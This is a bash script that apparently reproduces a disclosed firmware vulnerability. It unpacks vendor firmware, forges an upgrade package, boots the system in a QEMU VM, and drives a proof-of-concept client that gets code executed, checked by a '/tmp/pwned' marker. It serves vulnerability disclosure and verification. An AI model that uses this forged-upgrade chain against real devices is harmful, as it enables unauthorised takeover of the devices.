#!/bin/bash
# End-to-end reproduction of the B02-26 report from the vendor firmware file (read-only input).
# Everything is written under <report_dir>/_work (deleted by "./poc/reproduce.sh clean").
#   ./poc/reproduce.sh <firmware.bin>      unpack, forge, build VM, run negative control + PoC + stand-alone client
#   ./poc/reproduce.sh clean               remove _work and check that no VM of this report is left
# Needs: python3, debugfs, mkfs.ext3, truncate, objdump, qemu-system-x86_64 (KVM if available), node (screenshots).
set -euo pipefail
cd "$(dirname "$0")/.."
W=_work
if [[ ${1:-} == clean ]]; then
  cd "$PWD"; rm -rf -- "$W"
  echo "leftover VMs of this report: $(pgrep -a qemu-system | grep -c 'B02-26' || true)"
  exit 0
fi
FW=$(realpath "${1:?usage: reproduce.sh <firmware.bin>|clean}")
rm -rf -- "$W"; mkdir -p "$W"
python3 poc/unpack.py "$FW" "$W/x" | tail -6
debugfs -R "dump /usr/local/bin/upgraded $W/x/upgraded" "$W/x/rootfs.img" 2>/dev/null; sha256sum "$W/x/upgraded"
python3 poc/forge.py check "$FW"
python3 poc/forge.py make "$FW" "$W/poc_forged.bin"
python3 poc/forge.py make "$FW" "$W/poc_stale_crc.bin" --stale-crc
bash poc/emu/build_vm.sh "$W/x" "$W/vm" | tail -4
python3 poc/emu/run_vm.py --vm "$W/vm" --out "$W/runA" --pkg "stale=$W/poc_stale_crc.bin" --after 30 | tail -1
python3 poc/emu/run_vm.py --vm "$W/vm" --out "$W/runB" --pkg "forged=$W/poc_forged.bin" --neg-login --after 30 | tail -1
# stand-alone client against a manually started VM (same QEMU command line as run_vm.py)
OUT=$W/runC; mkdir -p "$OUT"
PORT=$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1",0)); print(s.getsockname()[1])')
python3 -I -c "import sys,shlex; sys.path.insert(0,'poc/emu'); import run_vm; print(shlex.join(run_vm.qemu_cmd('$W/vm','$OUT',$PORT,'kvm')))" > "$OUT/qemu.cmd"
bash "$OUT/qemu.cmd" > "$OUT/qemu.log" 2>&1 &
for i in $(seq 1 150); do grep -q POC_READY_3800 "$OUT/observer.log" 2>/dev/null && break; sleep 1; done
grep -q POC_READY_3800 "$OUT/observer.log" || { echo "daemon not ready" >&2; kill "$(cat "$W/vm/vm.pid")"; exit 1; }
echo "--- python3 poc/emu/poc_3800.py 127.0.0.1 $PORT $W/poc_forged.bin"
python3 poc/emu/poc_3800.py 127.0.0.1 "$PORT" "$W/poc_forged.bin" | tee "$OUT/session.log"
for i in $(seq 1 90); do grep -q 'MARKER /tmp/pwned FOUND' "$OUT/observer.log" 2>/dev/null && break; sleep 1; done
kill "$(cat "$W/vm/vm.pid")" 2>/dev/null || true
sleep 2
echo "--- guest evidence (runC)"; tr -d '\r' < "$OUT/observer.log" | grep -a -E 'Login success|script support ungrade|type:bin OK|MARKER /tmp/pwned|executed as uid|upgrade done|update ok' | cut -c1-160
echo "VMs left: $(pgrep -a qemu-system | grep -c 'B02-26' || true)"
